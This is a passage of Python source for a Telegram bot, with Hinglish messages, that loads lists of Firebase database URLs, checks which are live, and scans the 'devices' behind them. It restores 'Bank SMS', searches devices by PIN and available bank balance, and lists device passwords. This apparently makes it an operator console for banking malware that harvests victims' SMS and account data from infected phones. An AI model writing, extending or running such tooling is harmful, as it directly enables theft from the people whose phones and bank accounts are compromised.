        dead_line = f"⏭ dead skip: **{skipped_dead_scan}**\n" if skipped_dead_scan else ""
        await status_msg.edit_text(
            f"✅ **Done** · {filter_label}\n\n"
            f"📂 **{dbs_done}/{n}** DB\n"
            f"{dead_line}"
            f"📱 🟢 **{online}** · ⚫ **{offline}** · total **{dev_total}**\n"
            f"🏦 Bank SMS restored: **{sms_restored}** ({sms_devices} devices)\n"
            f"⏱️ {elapsed}s",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(
                [
                    *(_on_status_menu().inline_keyboard),
                    *(_search_export_menu().inline_keyboard),
                ]
            ),
        )
    except Exception as e:
        log.exception("scan")
        await context.bot.send_message(chat_id, f"Scan error: {e}")


async def _handle_txt_content(
    update: Update, context: ContextTypes.DEFAULT_TYPE, text: str
) -> None:
    if not update.message or not update.effective_chat:
        return
    chat_id = update.effective_chat.id
    try:
        cfg = parse_txt(text)
    except ValueError as e:
        await update.message.reply_text(f"Parse error: {e}")
        return

    found = len(cfg.panels)
    if found > MAX_PANELS_PER_FILE:
        cfg.panels = cfg.panels[:MAX_PANELS_PER_FILE]

    skipped_dead = 0
    parsed_n = len(cfg.panels)
    status_msg = await update.message.reply_text(
        f"📥 **{parsed_n}** URL parse ho gayi…", parse_mode="Markdown"
    )

    if VALIDATE_ON_ADD and cfg.panels:
        devices_path = cfg.devices_path or DEFAULT_DEVICES_PATH
        pool: WorkerPool | None = (
            context.application.bot_data.get("pool") if context.application else None
        )
        http = pool.client if pool and pool.client else None

        async def run_filter(client: httpx.AsyncClient) -> tuple[list, int]:
            return await filter_alive_panels(client, cfg.panels, devices_path)

        if http is None:
            async with httpx.AsyncClient(timeout=15.0) as tmp:
                alive, skipped_dead, _ = await run_filter(tmp)
        else:
            alive, skipped_dead, _ = await run_filter(http)
        cfg = UploadConfig(
            panels=alive, devices_path=cfg.devices_path, device_ids=cfg.device_ids
        )
        try:
            await status_msg.edit_text(
                f"🔍 check done · **{len(cfg.panels)}** valid · skip **{skipped_dead}**"
            )
        except Exception:
            pass

    incoming = _panels_from_cfg(cfg)
    existing: list[StoredPanel] = _hydrate_panels_from_disk(context, chat_id)
    was = len(existing)
    merged, new_n = _merge_panels(existing, incoming)
    prev_cfg: UploadConfig | None = context.chat_data.get(GLOBAL_CFG_KEY)
    if prev_cfg and prev_cfg.devices_path and not cfg.devices_path:
        cfg = UploadConfig(
            panels=cfg.panels,
            devices_path=prev_cfg.devices_path,
            device_ids=cfg.device_ids or prev_cfg.device_ids,
        )
    context.chat_data[ALL_PANELS_KEY] = merged
    context.chat_data[GLOBAL_CFG_KEY] = cfg
    _persist_panels(context, chat_id, merged, cfg)

    body = (
        f"📂 Is file: **{len(incoming)}** URL\n"
        f"➕ **Naye:** {new_n} · 🔁 duplicate skip: **{len(incoming) - new_n}**\n"
        f"📊 **Total ab: {len(merged)}** (pehle {was} → ab {len(merged)})"
    )
    if skipped_dead:
        body += f"\n⏭ dead/empty skip: **{skipped_dead}**"
    if found > MAX_PANELS_PER_FILE:
        body += f"\n(limit: pehle {MAX_PANELS_PER_FILE} lines is file se)"

    try:
        await status_msg.edit_text(
            body,
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(
                [
                    [InlineKeyboardButton("🔎 /on", callback_data="nav:onmenu")],
                    [InlineKeyboardButton("🧹 /clean", callback_data="act:tagsall")],
                ]
            ),
        )
    except Exception:
        await update.message.reply_text(body, parse_mode="Markdown")


async def on_document(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.message or not update.message.document:
        return
    if not await _require_auth(update):
        return
    doc = update.message.document
    tg_file = await doc.get_file()
    raw = bytes(await tg_file.download_as_bytearray())
    text = raw.decode("utf-8", errors="replace")
    await _handle_txt_content(update, context, text)


async def on_text(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.message or not update.message.text:
        return
    if not await _require_auth(update):
        return
    text = update.message.text.strip()
    if text.startswith("/"):
        return
    low = text.lower()
    if low in ("addtxt", "add", "upload"):
        await update.message.reply_text(
            "📎 **Sirf `.txt` file bhejo** (clip icon)\n"
            "Caption **optional** — alag se `addtxt` type mat karo.\n\n"
            "File ke andar Firebase URL honi chahiye."
        )
        return
    if "firebaseio" not in low and "firebasedatabase" not in low:
        return
    await _handle_txt_content(update, context, text)


async def on_callback(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    q = update.callback_query
    if not q or not q.data:
        return
    if not _allowed(update):
        await _deny(update)
        return
    try:
        await q.answer()
    except BadRequest:
        try:
            await q.message.reply_text(
                "Button expire — naya **`/search`** ya **`/on`** bhejo.",
                parse_mode="Markdown",
            )
        except Exception:
            pass
        return
    data = q.data
    sess = _get_session(context, update)

    if data == "nav:noop":
        return

    if data == "nav:onmenu":
        if not sess:
            await q.edit_message_text("Pehle txt / addtxt se Firebase load karo.")
            return
        await q.edit_message_text(
            f"🔎 Scan · **{len(sess.panels)}** Firebase\n**Step 1** — status:",
            parse_mode="Markdown",
            reply_markup=_on_status_menu(),
        )
        return

    if data == "nav:searchwiz":
        if not sess:
            await q.edit_message_text("Pehle `.txt` se Firebase load karo.")
            return
        if await _callback_busy_guard(q, context, "search"):
            return
        _search_wizard_reset(context)
        await _search_wizard_show_step(q.message, len(sess.panels), 1, context)
        return

    if data.startswith("swiz:"):
        if not sess:
            await q.edit_message_text("Pehle `.txt` load karo.")
            return
        if await _callback_busy_guard(q, context, "search"):
            return
        parts = data.split(":")
        w = _search_wizard_get(context)
        n_panels = len(sess.panels)
        tag = parts[1] if len(parts) > 1 else ""
        if tag == "st" and len(parts) > 2:
            w["st"] = parts[2]
            await _search_wizard_show_step(q.message, n_panels, 2, context)
        elif tag == "days" and len(parts) > 2:
            w["days"] = int(parts[2])
            await _search_wizard_show_step(q.message, n_panels, 3, context)
        elif tag == "pin" and len(parts) > 2:
            w["pin"] = parts[2]
            await _search_wizard_show_step(q.message, n_panels, 4, context)
        elif tag == "tier" and len(parts) > 2:
            w["tier"] = parts[2]
            w["avl_bal"] = parts[2] == "low_high"
            await _search_wizard_show_step(q.message, n_panels, 4, context)
        elif tag == "go":
            w.setdefault("tier", "low_high")
            w.setdefault("days", 1)
            w.setdefault("st", "online")
            opts = _search_wizard_opts(w)
            await q.edit_message_text(
                f"🔎 Search start · **{n_panels}** DB (counter aayega)…",
                parse_mode="Markdown",
            )
            cid = q.message.chat_id

            async def run(client):
                await _run_bank_search(context, cid, q.message, sess, opts, client)

            spawn_heavy_job(context, cid, q.message, run, job_kind="search")
        return

    if data == "nav:panels":
        if not sess:
            return
        await q.edit_message_text(
            f"📂 Total **{len(sess.panels)}** — select:",
            parse_mode="Markdown",
            reply_markup=_panel_select_menu(sess.panels),
        )
        return

    if data.startswith("search:"):
        if not sess:
            await q.edit_message_text("Pehle Firebase load karo.")
            return
        if await _callback_busy_guard(q, context, "search"):
            return
        mode = data.split(":")[1] if ":" in data else "online"
        _search_wizard_reset(context)
        w = _search_wizard_get(context)
        w["st"] = mode if mode in ("online", "offline", "both") else "online"
        w["days"] = 1
        w["tier"] = "low_high"
        w["avl_bal"] = True
        opts = _search_wizard_opts(w)
        await q.edit_message_text(f"🔎 Bank search ({mode})…")
        cid = q.message.chat_id

        async def run(client):
            await _run_bank_search(context, cid, q.message, sess, opts, client)

        spawn_heavy_job(context, cid, q.message, run, job_kind="search")
        return

    if data.startswith("scan:"):
        if not sess:
            await q.edit_message_text("Pehle Firebase load karo.")
            return
        if await _callback_busy_guard(q, context, "scan"):
            return
        parts = data.split(":")
        mode = parts[1] if len(parts) > 1 else "both"
        auto_clean = len(parts) > 2 and parts[2] == "clean"
        await q.edit_message_text(f"⚡ Scan start ({mode})…")
        cid = q.message.chat_id

        async def run(client):
            await _run_scan(context, cid, q.message, sess, mode, auto_clean, client)

        spawn_heavy_job(context, cid, q.message, run, job_kind="scan")
        return

    if not sess:
        await q.edit_message_text("Pehle txt se Firebase add karo.")
        return

    if data.startswith("sel:"):
        idx = int(data.split(":")[1])
        if idx < 0 or idx >= len(sess.panels):
            return
        context.chat_data[SELECTED_KEY] = idx
        p = sess.panels[idx]
        await q.edit_message_text(
            f"**{idx + 1}) {p.label}**\n`{p.url}`\n\nOperation:",
            parse_mode="Markdown",
            reply_markup=_action_menu(idx),
        )
        return

    explicit = sess.config.device_ids

    if data == "act:tagsall":
        await q.edit_message_text("🧹 Sab Firebase clean…")
        cid = q.message.chat_id

        async def run(client):
            await _run_full_clean(context, cid, q.message, sess, client)

        spawn_heavy_job(context, cid, q.message, run, job_kind="clean")
        return

    if not data.startswith("act:"):
        return
    parts = data.split(":")
    if len(parts) != 3:
        return
    _, action, idx_s = parts
    idx = int(idx_s)
    fb = sess.firebase_at(idx)
    panel = sess.panels[idx]
    await q.edit_message_text("Processing…")
    try:
        async with httpx.AsyncClient() as client:
            if action == "clean":
                changed = await fb.clean_dummy_devices(client, explicit)
                text = f"**Clean** — {panel.label}: **{len(changed)}** devices"
            elif action == "tags":
                changed, sd, vr = await fb.clean_tags(client, explicit)
                text = (
                    f"**Clean** — {panel.label}\n"
                    f"dev: **{len(changed)}** · spam del: **{sd}** · vault: **{vr}**"
                )
            elif action == "status":
                rows = await fb.status_report(client, explicit, ONLINE_THRESHOLD)
                on = sum(1 for _, st, _, _ in rows if st == "online")
                text = (
                    f"**{panel.label}** — 🟢 {on} / **{len(rows)}** devices\n"
                    + "\n".join(
                        f"`{d}` {s} {pw}" for d, s, _, pw in rows[:20]
                    )
                )
            else:
                text = "?"
        await q.edit_message_text(text, parse_mode="Markdown", reply_markup=_action_menu(idx))
    except Exception as e:
        await q.edit_message_text(f"Error: {e}", reply_markup=_action_menu(idx))


async def on_error(update: object, context: ContextTypes.DEFAULT_TYPE) -> None:
    log.exception("handler error: %s", context.error)
    try:
        if isinstance(update, Update):
            chat = update.effective_chat
            if chat:
                await context.bot.send_message(
                    chat.id,
                    "⚠️ Command fail ho gayi — **dubara** `/on` ya `/clean`.\n"
                    "Stuck ho to `/cancel`.",
                    parse_mode="Markdown",
                )
    except Exception:
        pass


async def _post_init(app: Application) -> None:
    bootstrap_from_env()
    pool = WorkerPool()
    await pool.start()
    app.bot_data["pool"] = pool
    owners, _ = list_authorized()
    log.info(
        "Workers: max_parallel_chats=%s panel_concurrency=%s owners=%s",
        MAX_PARALLEL_CHATS,
        PANEL_CONCURRENCY,
        owners,
    )


async def _post_shutdown(app: Application) -> None:
    pool: WorkerPool | None = app.bot_data.get("pool")
    if pool:
        await pool.stop()


def main() -> None:
    if not TOKEN:
        raise SystemExit("Set TELEGRAM_BOT_TOKEN in .env")
    app = (
        Application.builder()
        .token(TOKEN)
        .connect_timeout(60)
        .read_timeout(60)
        .write_timeout(60)
        .get_updates_read_timeout(90)
        .concurrent_updates(True)
        .post_init(_post_init)
        .post_shutdown(_post_shutdown)
        .build()
    )
    app.add_error_handler(on_error)
    app.add_handler(CommandHandler("myid", cmd_myid))
    app.add_handler(CommandHandler("auth", cmd_auth))
    app.add_handler(CommandHandler("unauth", cmd_unauth))
    app.add_handler(CommandHandler("users", cmd_users))
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("help", cmd_start))
    app.add_handler(CommandHandler("set", cmd_set))
    app.add_handler(CommandHandler("db", cmd_db))
    app.add_handler(CommandHandler("clearlist", cmd_clearlist))
    app.add_handler(CommandHandler("clear", cmd_clearlist))
    app.add_handler(CommandHandler("on", cmd_on))
    app.add_handler(CommandHandler("clean", cmd_clean))
    app.add_handler(CommandHandler("search", cmd_search))
    app.add_handler(CommandHandler("searchbank", cmd_search))
    app.add_handler(CommandHandler("cancel", cmd_cancel))
    app.add_handler(CommandHandler("stop", cmd_cancel))
    app.add_handler(MessageHandler(filters.Document.ALL, on_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))
    app.add_handler(CallbackQueryHandler(on_callback))
    log.info("Bot starting (access: owner-gated)")
    app.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()